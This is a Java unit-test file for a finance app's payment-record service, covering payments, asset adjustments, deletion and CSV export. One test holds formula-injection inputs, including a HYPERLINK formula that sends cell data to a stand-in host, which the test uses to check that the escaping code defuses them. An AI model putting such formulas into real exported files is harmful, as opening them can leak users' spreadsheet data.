package dev.luigrocha.finance.payment;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

import dev.luigrocha.finance.asset.Asset;
import dev.luigrocha.finance.asset.AssetRepository;
import dev.luigrocha.finance.asset.AssetService;
import dev.luigrocha.finance.asset.AssetType;
import dev.luigrocha.finance.asset.Liquidity;
import dev.luigrocha.finance.common.error.ConflictException;
import dev.luigrocha.finance.common.error.NotFoundException;
import dev.luigrocha.finance.common.money.CurrencyCode;
import dev.luigrocha.finance.common.money.FxConverter;
import dev.luigrocha.finance.schedule.PaymentType;
import dev.luigrocha.finance.schedule.ScheduledPayment;
import dev.luigrocha.finance.schedule.ScheduledPaymentDeleted;
import dev.luigrocha.finance.schedule.ScheduledPaymentQueries;
import dev.luigrocha.finance.schedule.ScheduledPaymentRepository;
import dev.luigrocha.finance.space.CurrentSpace;
import dev.luigrocha.finance.user.CurrentUser;
import java.io.IOException;
import java.math.BigDecimal;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Clock;
import java.time.Instant;
import java.time.LocalDate;
import java.time.YearMonth;
import java.time.ZoneOffset;
import java.util.ArrayList;
import java.util.List;
import java.util.Optional;
import java.util.concurrent.atomic.AtomicReference;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.mockito.ArgumentCaptor;
import org.springframework.context.ApplicationEventPublisher;
import org.springframework.test.util.ReflectionTestUtils;

class PaymentRecordServiceTest {

    private static final Clock DEC_6_2026 = Clock.fixed(Instant.parse("2026-12-06T12:00:00Z"), ZoneOffset.UTC);
    private static final LocalDate TODAY = LocalDate.of(2026, 12, 6);

    private final PaymentRecordRepository repository = mock(PaymentRecordRepository.class);
    private final ScheduledPaymentRepository scheduled = mock(ScheduledPaymentRepository.class);
    private final AssetRepository assetRepository = mock(AssetRepository.class);
    private final CurrentUser currentUser = mock(CurrentUser.class);
    private final CurrentSpace currentSpace = mock(CurrentSpace.class);
    private final List<PaymentRecord> stored = new ArrayList<>();
    private final List<Object> published = new ArrayList<>();

    private ScheduledPayment rent;
    private ScheduledPayment salary;

    @TempDir
    Path exportDir;

    @BeforeEach
    void setUp() {
        when(currentUser.id()).thenReturn(1L);
        when(currentSpace.id()).thenReturn(1L);
        when(currentSpace.allows(any(), any())).thenReturn(true);
        rent = scheduledPayment(3L, "Rent, apt 101", new BigDecimal("2300.00"), PaymentType.RENT);
        salary = scheduledPayment(4L, "Salary", new BigDecimal("8700.00"), PaymentType.INCOME);
        when(scheduled.findByIdAndSpaceId(3L, 1L)).thenReturn(Optional.of(rent));
        when(scheduled.findByIdAndSpaceId(4L, 1L)).thenReturn(Optional.of(salary));
        when(scheduled.findBySpaceIdOrderByDayOfMonthAscIdAsc(1L)).thenReturn(List.of(rent, salary));
        when(repository.saveAndFlush(any())).thenAnswer(inv -> {
            PaymentRecord r = inv.getArgument(0);
            ReflectionTestUtils.setField(r, "id", 10L + stored.size());
            stored.add(r);
            return r;
        });
        when(repository.findBySpaceIdOrderByPeriodDescPaidOnDescIdDesc(1L)).thenAnswer(inv -> List.copyOf(stored));
    }

    /** Wires the service with a publisher that delivers events synchronously, like Spring outside a transaction. */
    private PaymentRecordService service(String exportDirectory) {
        PaymentRegisterExporter exporter = new PaymentRegisterExporter(exportDirectory);
        AtomicReference<PaymentRegisterExportListener> listener = new AtomicReference<>();
        ApplicationEventPublisher events = event -> {
            published.add(event);
            if (event instanceof PaymentRegisterChanged changed && listener.get() != null) {
                listener.get().onRegisterChanged(changed);
            }
        };
        PaymentRecordService service = new PaymentRecordService(repository, new ScheduledPaymentQueries(scheduled),
                new AssetService(assetRepository, currentSpace, currentUser, DEC_6_2026), new FxConverter(new BigDecimal("5.00")),
                events, currentSpace, currentUser, DEC_6_2026);
        listener.set(new PaymentRegisterExportListener(service, exporter));
        return service;
    }

    private PaymentRecordService service() {
        return service("");
    }

    @Test
    void payDefaultsToTodayScheduledAmountAndCurrentPeriod() {
        PaymentRecordDto dto = service().pay(3L, null);

        assertThat(dto.paidOn()).isEqualTo(TODAY);
        assertThat(dto.period()).isEqualTo(YearMonth.of(2026, 12));
        assertThat(dto.amount()).isEqualByComparingTo("2300.00");
        assertThat(dto.currency()).isEqualTo(CurrencyCode.BRL);
        assertThat(dto.name()).isEqualTo("Rent, apt 101");
        assertThat(dto.fromAssetId()).isNull();
        assertThat(stored.get(0).getAssetDelta()).isNull();
    }

    @Test
    void periodDefaultsToTheMonthOfPaidOn() {
        PaymentRecordDto dto = service().pay(3L, new PayRequest(LocalDate.of(2026, 11, 28), new BigDecimal("2250.00"),
                null, null, "  early  "));

        assertThat(dto.period()).isEqualTo(YearMonth.of(2026, 11));
        assertThat(dto.amount()).isEqualByComparingTo("2250.00");
        assertThat(dto.note()).isEqualTo("early");
    }

    @Test
    void secondPaymentForTheSamePeriodIsAConflict() {
        when(repository.existsByScheduledPaymentIdAndPeriod(3L, "2026-12")).thenReturn(true);

        assertThatThrownBy(() -> service().pay(3L, null)).isInstanceOf(ConflictException.class)
                .hasMessageContaining("2026-12");
        verify(repository, never()).saveAndFlush(any());
    }

    @Test
    void unknownScheduledPaymentIsNotFound() {
        when(scheduled.findByIdAndSpaceId(99L, 1L)).thenReturn(Optional.empty());

        assertThatThrownBy(() -> service().pay(99L, null)).isInstanceOf(NotFoundException.class);
    }

    @Test
    void outflowDecreasesTheAssetAndDeleteRevertsIt() {
        Asset cash = asset(1L, AssetType.CASH, CurrencyCode.BRL, "5000.00");

        service().pay(3L, new PayRequest(null, null, null, 1L, null));
        assertThat(cash.getValue()).isEqualByComparingTo("2700.00");
        assertThat(cash.getUpdatedAt()).isEqualTo(TODAY);

        PaymentRecord record = stored.get(0);
        when(repository.findByIdAndSpaceId(record.getId(), 1L)).thenReturn(Optional.of(record));
        service().delete(record.getId());

        assertThat(cash.getValue()).isEqualByComparingTo("5000.00");
        verify(repository).delete(record);
    }

    @Test
    void deletingTheScheduledPaymentUndoesItsRecordsAndTheirAssetAdjustments() {
        Asset cash = asset(1L, AssetType.CASH, CurrencyCode.BRL, "5000.00");
        PaymentRecordService service = service();
        service.pay(3L, new PayRequest(null, null, YearMonth.of(2026, 11), 1L, null));
        service.pay(3L, new PayRequest(null, null, null, 1L, null));
        assertThat(cash.getValue()).isEqualByComparingTo("400.00");
        when(repository.findBySpaceIdAndScheduledPaymentId(1L, 3L)).thenReturn(List.copyOf(stored));
        published.clear();

        service.onScheduledPaymentDeleted(new ScheduledPaymentDeleted(1L, 3L));

        assertThat(cash.getValue()).isEqualByComparingTo("5000.00");
        stored.forEach(r -> verify(repository).delete(r));
        assertThat(published).containsExactly(new PaymentRegisterChanged(1L));
    }

    @Test
    void deletingAScheduledPaymentWithoutRecordsPublishesNothing() {
        service().onScheduledPaymentDeleted(new ScheduledPaymentDeleted(1L, 4L));

        assertThat(published).isEmpty();
        verify(repository, never()).delete(any());
    }

    @Test
    void incomeIntoAUsdAssetIsConvertedAndIncreasesIt() {
        Asset usd = asset(2L, AssetType.INVESTMENT, CurrencyCode.USD, "100.00");

        service().pay(4L, new PayRequest(null, null, null, 2L, null));   // 8700 BRL / 5.00 = 1740 USD

        assertThat(usd.getValue()).isEqualByComparingTo("1840.00");
        assertThat(stored.get(0).getAssetDelta()).isEqualByComparingTo("1740.00");

        PaymentRecord record = stored.get(0);
        when(repository.findByIdAndSpaceId(record.getId(), 1L)).thenReturn(Optional.of(record));
        service().delete(record.getId());
        assertThat(usd.getValue()).isEqualByComparingTo("100.00");
    }

    @Test
    void nonDebtAssetMayGoNegativeAndDebtsAreNotTouched() {
        Asset cash = asset(1L, AssetType.CASH, CurrencyCode.BRL, "100.00");
        Asset debt = asset(5L, AssetType.DEBT, CurrencyCode.BRL, "-3200.00");

        service().pay(3L, new PayRequest(null, null, null, 1L, null));
        service().pay(4L, new PayRequest(null, null, null, 5L, null));

        assertThat(cash.getValue()).isEqualByComparingTo("-2200.00");
        assertThat(debt.getValue()).isEqualByComparingTo("-3200.00");
        assertThat(stored.get(1).getFromAssetId()).isEqualTo(5L);
        assertThat(stored.get(1).getAssetDelta()).isNull();
    }

    @Test
    void revertSkipsAnAssetThatNoLongerExists() {
        PaymentRecord record = new PaymentRecord(1L, 1L, 3L, YearMonth.of(2026, 12), TODAY, BigDecimal.TEN,
                CurrencyCode.BRL, 1L, new BigDecimal("-10.00"), null);
        when(repository.findByIdAndSpaceId(7L, 1L)).thenReturn(Optional.of(record));
        when(assetRepository.findByIdAndSpaceId(1L, 1L)).thenReturn(Optional.empty());

        service().delete(7L);

        verify(repository).delete(record);
    }

    @Test
    void exportFileIsWrittenAfterCreateAndDelete() throws IOException {
        PaymentRecordService service = service(exportDir.resolve("sync").toString());

        service.pay(3L, null);
        Path file = exportDir.resolve("sync").resolve("registro_pagos.csv");
        assertThat(Files.readAllLines(file)).containsExactly(
                "period,paid_on,name,type,amount,currency",
                "2026-12,2026-12-06,\"Rent, apt 101\",RENT,2300.00,BRL");

        PaymentRecord record = stored.get(0);
        when(repository.findByIdAndSpaceId(record.getId(), 1L)).thenReturn(Optional.of(record));
        stored.clear();
        service.delete(record.getId());

        assertThat(Files.readAllLines(file)).containsExactly("period,paid_on,name,type,amount,currency");
        try (var files = Files.list(file.getParent())) {
            assertThat(files).containsExactly(file);   // no temp files left behind
        }
    }

    @Test
    void exportFailureNeverFailsTheRequest() throws IOException {
        Path notADirectory = Files.writeString(exportDir.resolve("blocker"), "x");

        PaymentRecordDto dto = service(notADirectory.toString()).pay(3L, null);

        assertThat(dto.id()).isNotNull();
    }

    @Test
    void listDefaultsToTheCurrentMonth() {
        PaymentRecord record = new PaymentRecord(1L, 1L, 4L, YearMonth.of(2026, 12), TODAY, BigDecimal.ONE,
                CurrencyCode.BRL, null, null, null);
        when(repository.findBySpaceIdAndPeriodOrderByPaidOnAscIdAsc(1L, "2026-12")).thenReturn(List.of(record));

        assertThat(service().list(null)).extracting(PaymentRecordDto::name).containsExactly("Salary");
    }

    @Test
    void csvEscapesQuotes() {
        assertThat(PaymentRecordService.escape("Say \"hi\"")).isEqualTo("\"Say \"\"hi\"\"\"");
        assertThat(PaymentRecordService.escape("Plain")).isEqualTo("Plain");
    }

    @Test
    void csvNeutralizesFormulasInTextCellsButKeepsNumbersNumeric() {
        assertThat(PaymentRecordService.escape("=HYPERLINK(\"https://x.example/?\"&A1,\"x\")"))
                .isEqualTo("\"'=HYPERLINK(\"\"https://x.example/?\"\"&A1,\"\"x\"\")\"");
        assertThat(PaymentRecordService.escape("+1")).isEqualTo("'+1");
        assertThat(PaymentRecordService.escape("-2+3")).isEqualTo("'-2+3");
        assertThat(PaymentRecordService.escape("@SUM(A1)")).isEqualTo("'@SUM(A1)");
        assertThat(PaymentRecordService.escape("\tTab")).isEqualTo("'\tTab");
        assertThat(PaymentRecordService.escape("\rCR")).isEqualTo("\"'\rCR\"");
        assertThat(PaymentRecordService.escape("Rent = 1")).isEqualTo("Rent = 1");

        ScheduledPayment evil = scheduledPayment(5L, "=1+1", new BigDecimal("10.00"), PaymentType.INCOME);
        when(scheduled.findByIdAndSpaceId(5L, 1L)).thenReturn(Optional.of(evil));
        when(scheduled.findBySpaceIdOrderByDayOfMonthAscIdAsc(1L)).thenReturn(List.of(rent, salary, evil));
        PaymentRecordService service = service();
        service.pay(5L, new PayRequest(TODAY, new BigDecimal("10.00"), null, null, null));
        assertThat(service.exportCsv()).contains(",'=1+1,INCOME,10.00,BRL");
    }

    private Asset asset(Long id, AssetType type, CurrencyCode currency, String value) {
        Asset asset = new Asset(1L, 1L, "Asset " + id, type, currency, new BigDecimal(value),
                type == AssetType.DEBT ? Liquidity.DEBT : Liquidity.HIGH, LocalDate.of(2026, 1, 1));
        ReflectionTestUtils.setField(asset, "id", id);
        when(assetRepository.findByIdAndSpaceId(id, 1L)).thenReturn(Optional.of(asset));
        return asset;
    }

    private static ScheduledPayment scheduledPayment(Long id, String name, BigDecimal amount, PaymentType type) {
        ScheduledPayment p = new ScheduledPayment(1L, 1L, name, 5, amount, CurrencyCode.BRL, null, type);
        ReflectionTestUtils.setField(p, "id", id);
        return p;
    }
}
